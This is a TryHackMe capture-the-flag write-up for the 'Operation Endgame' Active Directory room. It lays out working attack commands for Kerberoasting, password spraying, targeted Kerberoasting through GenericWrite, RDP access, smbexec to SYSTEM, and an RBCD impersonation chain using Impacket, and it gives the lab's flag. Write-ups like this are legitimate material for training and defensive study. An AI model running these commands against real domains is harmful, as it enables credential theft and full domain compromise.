---
tags:
  - CTF
  - TryHackMe
  - writeup
  - active-directory
  - bloodhound
  - dacl-abuse
  - impacket
  - kerberoasting
  - password-spraying
  - rbcd
  - rdp
  - windows
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}
---

# Operation Endgame — TryHackMe

## Summary
A Windows Domain Controller (`ad.thm.local`, domain `thm.local`). Guest account is enabled and misconfigured. The intended path chains Kerberoasting → password spraying → DACL abuse → RDP → credential in script → SYSTEM. An unintended path exploits `GenericWrite` on the DC object itself to perform full RBCD from the guest account.

---

## Flag

| Flag | Value |
|---|---|
| Administrator flag | `THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}` |

---

## Enumeration
```bash
echo "<IP> ad.thm.local thm.local" >> /etc/hosts

nmap -T4 -n -sC -sV -Pn -p- <IP>
# 53 DNS, 88 Kerberos, 389/636/3268/3269 LDAP, 445 SMB
# 3389 RDP, 80/443 IIS
# Hostname: AD, Domain: thm.local → Domain Controller confirmed

# Confirm guest access
nxc smb ad.thm.local -u 'guest' -p ''
# [+] thm.local\guest: (anonymous LDAP + SMB read on IPC$)
```

---

## Intended Path

### Step 1 — Kerberoasting as Guest

Guest account can authenticate to LDAP — enough to request TGS hashes for accounts with SPNs set.

```bash
nxc ldap ad.thm.local -u 'guest' -p '' --kerberoasting kerberoastables.txt
# Finds: CODY_ROY — member of Remote Desktop Users, has SPN set
# Outputs: $krb5tgs$23$*CODY_ROY$THM.LOCAL$...

john kerberoastables.txt --wordlist=/usr/share/wordlists/rockyou.txt
# cody_roy password cracked
```

### Step 2 — BloodHound Enumeration

```bash
bloodhound-ce-python -u 'cody_roy@thm.local' -p '<password>' \
  --zip -dc ad.thm.local -c All -d thm.local \
  -ns <IP> --dns-timeout 10 --dns-tcp
# cody_roy has no significant direct privileges
# zachary_hunt → jerri_lancaster: GenericWrite (key finding)
```

### Step 3 — Password Spraying

> [!tip] Always Spray After Cracking
> Password reuse across domain accounts is the rule, not the exception. A single cracked service account password may unlock several user accounts.

cody_roy's cracked password may be reused across accounts.

```bash
# Enumerate all domain users
nxc ldap ad.thm.local -u 'cody_roy' -p '<password>' --users > users.txt

# Spray cracked password across all users
nxc smb ad.thm.local -u users.txt -p '<password>' --continue-on-success
# [+] CODY_ROY — known
# [+] ZACHARY_HUNT — password reuse confirmed
```

### Step 4 — Targeted Kerberoasting via DACL Abuse (zachary_hunt → jerri_lancaster)

> [!important] GenericWrite Enables Targeted Kerberoasting
> GenericWrite on a user object lets you set arbitrary attributes including `servicePrincipalName`. This makes any account Kerberoastable on demand, even without an existing SPN. `targetedKerberoast.py` automates the add/request/remove cycle.

BloodHound shows zachary_hunt has **GenericWrite** over jerri_lancaster. GenericWrite allows adding a temporary SPN — enabling targeted Kerberoasting of any account regardless of whether it originally had an SPN.

```bash
python3 targetedKerberoast.py -v -d 'thm.local' \
  -u 'ZACHARY_HUNT' -p '<password>' \
  --dc-host ad.thm.local \
  --request-user JERRI_LANCASTER
# Temporarily adds SPN to jerri_lancaster
# Captures TGS hash
# Removes SPN (cleanup automatic)

john jerri_lancaster.hash --wordlist=/usr/share/wordlists/rockyou.txt
# jerri_lancaster password cracked
```

### Step 5 — RDP as jerri_lancaster (Remote Desktop Users group)

```bash
xfreerdp /v:ad.thm.local /u:'jerri_lancaster' /p:'<password>' \
  /dynamic-resolution /clipboard /cert:ignore
# Profile creation errors on first login — ignore them
# WIN+R → cmd to get a command prompt
```

### Step 6 — Credentials in Automation Script

> [!tip] Hunt for Creds in Non-Standard Directories
> `C:\Scripts`, `C:\inetpub`, `C:\Shares`, and scheduled task XML are reliable hunting grounds for hardcoded credentials after landing RDP or a shell.

```powershell
# Enumerate C:\
dir C:\
# C:\Scripts directory — non-standard, suspicious

type C:\Scripts\syncer.ps1
# Contains hardcoded credentials for sanford_daugherty
```

### Step 7 — Local Admin → SYSTEM via smbexec

```bash
nxc smb ad.thm.local -u 'sanford_daugherty' -p '<password>'
# (Pwn3d!) — local administrator confirmed

smbexec.py 'THM.LOCAL/SANFORD_DAUGHERTY:<password>@ad.thm.local'
# whoami → nt authority\system

type C:\Users\Administrator\Desktop\flag.txt.txt
# THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}
```

---

## Unintended Path — RBCD from Guest

> [!warning] GenericWrite on DC = Instant Domain Compromise
> The guest account having GenericWrite over the DC object bypasses the entire intended chain. Always check DACL misconfigurations in BloodHound before assuming you need a longer attack path.

BloodHound reveals guest has **GenericWrite over the DC object itself** — an extreme misconfiguration. This allows RBCD to full domain compromise in two steps, no Kerberoasting required.

```bash
# Step 1: Set msDS-AllowedToActOnBehalfOfOtherIdentity on DC
# (delegate from cody_roy, who already has an SPN)
rbcd.py THM.LOCAL/guest -no-pass -dc-ip <IP> \
  -delegate-to AD$ -delegate-from CODY_ROY -action write

# Step 2: Request TGS impersonating Administrator via S4U2Proxy
getST.py -impersonate "Administrator" \
  -spn "cifs/ad.thm.local" -k -no-pass \
  'THM.LOCAL/CODY_ROY:<password>'
# Saves: Administrator@cifs_ad.thm.local@THM.LOCAL.ccache

# Step 3: Use ticket for SYSTEM shell
KRB5CCNAME=Administrator@cifs_ad.thm.local@THM.LOCAL.ccache \
  smbexec.py -k -no-pass Administrator@ad.thm.local
# whoami → nt authority\system
```

---

## Attack Chain Summary (Intended)

```
Guest → LDAP Kerberoasting → cody_roy hash → crack
  → Password spray → zachary_hunt (reuse)
  → BloodHound: zachary_hunt GenericWrite → jerri_lancaster
  → Targeted Kerberoasting → jerri_lancaster hash → crack
  → RDP as jerri_lancaster (Remote Desktop Users)
  → C:\Scripts\syncer.ps1 → sanford_daugherty creds
  → smbexec (local admin → Pwn3d!) → SYSTEM → flag
```

---

## Key Concepts

**Kerberoasting**
Any authenticated domain user (including guest) can request TGS tickets for accounts with SPNs. The encrypted ticket can be cracked offline. Weak passwords on service accounts = full credential compromise with zero noise on the DC.

**Password Spraying**
One password across many accounts. Lower lockout risk than brute-forcing a single account. Cracked service account passwords are often reused — always spray after cracking any domain credential.

**Targeted Kerberoasting (GenericWrite)**
GenericWrite on a user object allows setting arbitrary attributes — including `servicePrincipalName`. Adding a temporary SPN makes any account Kerberoastable on demand. `targetedKerberoast.py` automates the add/request/remove cycle cleanly.

**Credentials in Scripts**
Automation scripts storing plaintext credentials (`syncer.ps1`, backup scripts, scheduled task configs) are endemic in AD environments. `C:\Scripts`, `C:\inetpub`, `C:\Shares`, and task scheduler XML are reliable hunting grounds post-RDP.

**Resource-Based Constrained Delegation (RBCD)**
If you have `GenericWrite` (or `WriteProperty`) over a computer object, you can set `msDS-AllowedToActOnBehalfOfOtherIdentity` to allow an account you control to impersonate any domain user to that computer. Combined with S4U2Proxy, this produces a TGS for any user — including Administrator — to any service on the target machine.

**GenericWrite on DC = Domain Compromise**
The guest account having GenericWrite over the DC object is a critical misconfiguration. It bypasses the entire intended chain and allows instant domain takeover via RBCD with credentials you already have.

---

## Tools

| Tool | Purpose |
|---|---|
| `nxc` (NetExec) | SMB/LDAP auth checks, Kerberoasting, user enum, password spray |
| `bloodhound-ce-python` | AD object and ACL collection |
| `john` | TGS hash cracking |
| `targetedKerberoast.py` | Targeted Kerberoasting via GenericWrite |
| `xfreerdp` | RDP session |
| `smbexec.py` (Impacket) | Shell via SMB as local admin |
| `rbcd.py` (Impacket) | Set RBCD delegation attribute |
| `getST.py` (Impacket) | S4U2Proxy TGS request for impersonation |

---

## Lessons Learned

1. **Guest account LDAP access = Kerberoasting surface.** Anonymous LDAP bind or guest access is often overlooked in AD hardening. It exposes the full list of Kerberoastable accounts without any credentials.

2. **Always spray cracked passwords immediately.** Password reuse across domain accounts is the rule, not the exception. A single cracked service account password may unlock several user accounts.

3. **BloodHound before you act.** The DACL abuse path (GenericWrite → targeted Kerberoast) was only visible in BloodHound. Manual enumeration wouldn't surface it reliably.

4. **Scripts in non-standard directories are credential gold.** `C:\Scripts\syncer.ps1` with hardcoded domain credentials is a finding that ends engagements. Audit automation scripts as part of every internal pentest.

5. **GenericWrite on any AD object is a critical finding.** On a user: targeted Kerberoasting. On a computer: RBCD. On the DC itself: full domain compromise. Always check DACL misconfigurations in BloodHound before assuming you're stuck.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `john` | Password hash cracking |
| `CrackMapExec` | SMB/AD enumeration |
| `BloodHound` | Active Directory attack path mapping |
| `Impacket` | AD / SMB exploitation |

---

*TryHackMe — Operation Endgame | Pwned*
